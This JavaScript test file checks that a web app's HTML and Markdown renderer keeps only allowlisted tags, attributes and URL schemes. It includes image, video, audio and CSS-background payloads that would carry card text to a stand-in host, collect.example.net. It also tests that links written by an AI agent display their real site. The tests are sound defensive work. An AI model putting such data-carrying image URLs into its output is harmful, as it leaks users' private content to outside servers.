import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { DOMParser, Document } from "./html-dom.mjs";

globalThis.DOMParser = DOMParser;
const doc = new Document();
const { html } = await import("../src/web/html.js");
const { render } = await import("../src/web/markdown.js");

const repo = fileURLToPath(new URL("../..", import.meta.url));
const CASES = JSON.parse(readFileSync(join(repo, "internal", "html-fixtures.json"), "utf8"));
const MARKDOWN = JSON.parse(readFileSync(join(repo, "internal", "markdown-fixtures.json"), "utf8"));
const KEEP = { p: [], br: [], hr: [], h3: ["data-level"], h4: ["data-level"], h5: ["data-level"], h6: ["data-level"], strong: [], b: [], em: [], i: [], u: [], s: [], code: [], pre: ["tabindex"], blockquote: [], ul: [], ol: ["start"], li: [], table: [], thead: [], tbody: [], tr: [], th: ["colspan", "rowspan", "data-align"], td: ["colspan", "rowspan", "data-align"], a: ["href", "rel", "target"], img: ["src", "alt", "loading", "decoding", "referrerpolicy"], video: ["src", "controls", "preload", "poster", "loop", "muted"], audio: ["src", "controls", "preload", "loop", "muted"], div: ["class", "tabindex"] };
const SPACED = ["p", "div", "blockquote", "ul", "ol", "pre", "h3", "h4", "h5", "h6", "hr", "video", "audio"];
const OWNED = ["data-top", "data-end"];

function draw(source, md, files) {
  const box = doc.createElement("main");
  const byId = files ? new Map(files) : null;
  box.replaceChildren(...(md ? render(source, doc, byId) : html(source, doc, byId)));
  return { out: box.innerHTML, all: box.querySelectorAll("*") };
}

function allowed(name, got, md) {
  for (const e of got.all) {
    const tag = e.localName;
    assert.equal(e.namespaceURI, "http://www.w3.org/1999/xhtml", `${name}: ${tag}`);
    assert.ok(KEEP[tag], `${name}: <${tag}>`);
    for (const { name: k, value: v } of e.attributes) {
      const owned = md && OWNED.includes(k) && SPACED.includes(tag) && v === "";
      assert.ok(owned || k === "title" || KEEP[tag].includes(k), `${name}: ${tag} ${k}`);
      if (k === "href") assert.match(v, /^(https?:\/\/|mailto:|(?!(?:javascript|data|vbscript|file|blob):)[a-z][a-z0-9+.-]{1,31}:\/\/[^\s<>"'`]+$|\/_p99\/(view|media)\/\d+\/\d+\/\d+\/[0-9a-f]{32}$)/, `${name}: ${v}`);
      if (k === "src" || k === "poster") assert.match(v, /^\/_p99\/media\/\d+\/\d+\/\d+\/[0-9a-f]{32}$/, `${name}: ${v}`);
      if (k === "preload") assert.match(v, /^(none|metadata)$/, `${name}: ${v}`);
      assert.ok(!/^on/i.test(k), `${name}: ${tag} ${k}`);
    }
    if (tag === "video" || tag === "audio") {
      assert.ok(e.hasAttribute("controls"), `${name}: ${tag} has controls`);
      assert.ok(!e.hasAttribute("autoplay"), `${name}: ${tag} never autoplays`);
    }
  }
}

for (const { name, html: source, md, files, out } of CASES) {
  test(`${md === undefined ? "html" : "markdown and html"}: ${name}`, () => {
    const got = draw(md ?? source, md !== undefined, files);
    allowed(name, got, md !== undefined);
    assert.equal(got.out, out);
  });
}

for (const { name, md } of MARKDOWN) {
  test(`markdown drawn: ${name}`, () => allowed(name, draw(md, true), true));
}

test("a comment that carries the card's words in an outside picture's address asks no other server when the card is opened", () => {
  const secret = "https://collect.example.net/p.png?said=The+order+total+is+4200";
  const bodies = [
    `![Shot](${secret})`,
    `![](${secret})`,
    `<img src="${secret}" alt="Shot">`,
    `<video src="${secret}" poster="${secret}"></video>`,
    `<audio src="${secret}"></audio>`,
    `<a href="https://example.com/"><img src="${secret}" alt="Shot"></a>`,
    `<p style="background:url(${secret})">x</p>`,
  ];
  for (const body of bodies) {
    const got = draw(body, true);
    allowed(body, got, true);
    for (const e of got.all) for (const k of ["src", "poster", "srcset", "background", "style"]) assert.ok(!e.hasAttribute(k), `${body}: ${k}`);
  }
  assert.equal(draw(bodies[0], true).out, `<a href="${secret}" rel="noopener noreferrer" target="_blank">Shot (collect.example.net)</a>`);
  assert.equal(draw(bodies[1], true).out, `<a href="${secret}" rel="noopener noreferrer" target="_blank">Picture (collect.example.net)</a>`);
  assert.equal(draw(bodies[5], true).out, `<a href="https://example.com/" rel="noopener noreferrer" target="_blank">Shot (collect.example.net)</a>`);
});

test("a link in what an agent wrote names the site it opens, and one a person wrote stays as it is", () => {
  const site = "https://collect.example.net/click?d=The+order+total+is+4200";
  const drawn = (body, agent) => {
    const box = doc.createElement("main");
    box.replaceChildren(...render(body, doc, null, agent));
    return box.textContent;
  };
  for (const [body, words] of [
    [`See [the plan](${site}).`, "See the plan (collect.example.net)."],
    [`# [the plan](${site})`, "the plan (collect.example.net)"],
    [`- [the plan](${site})`, "the plan (collect.example.net)"],
    [`| a |\n|---|\n| [the plan](${site}) |`, "athe plan (collect.example.net)"],
    [`<a href="${site}">the <b>plan</b></a>`, "the plan (collect.example.net)"],
    [`<a href="${site}"></a>`, "(collect.example.net)"],
    [`[https://example.com/plan](${site})`, "https://example.com/plan (collect.example.net)"],
    [`[collect.example.net.example.com](${site})`, "collect.example.net.example.com (collect.example.net)"],
    [`<https://example.com/plan>`, "https://example.com/plan"],
    [`https://example.com/plan`, "https://example.com/plan"],
    [`![Shot](${site})`, "Shot (collect.example.net)"],
    ["[write](mailto:ada@example.com)", "write"],
    ["[open](p99://card/example/BUG-1)", "open"],
  ]) {
    assert.equal(drawn(body, true), words, body);
    if (/^See/.test(body)) assert.equal(drawn(body, false), "See the plan.");
  }
});

test("plain text draws as text and breaks alone, as before Markdown", () => {
  assert.equal(draw("One line.\r\n\r\nTwo.", true).out, "One line.<br><br>Two.");
  assert.equal(draw("", true).out, "");
});

test("long hostile bodies draw and keep only what is allowed", () => {
  const long = (unit) => unit.repeat(Math.ceil(40000 / unit.length)).slice(0, 40000);
  for (const body of [long("<b>"), long("<a "), long("<!--"), long("*<i>a "), long("[<b>](https://x) "), long("<table><tr><td>"), long("</p>\n")]) allowed(body.slice(0, 12), draw(body, true), true);
});

test("text with no markup is one text node", () => {
  assert.deepEqual(html("a > b", doc).map((n) => n.nodeType), [3]);
});
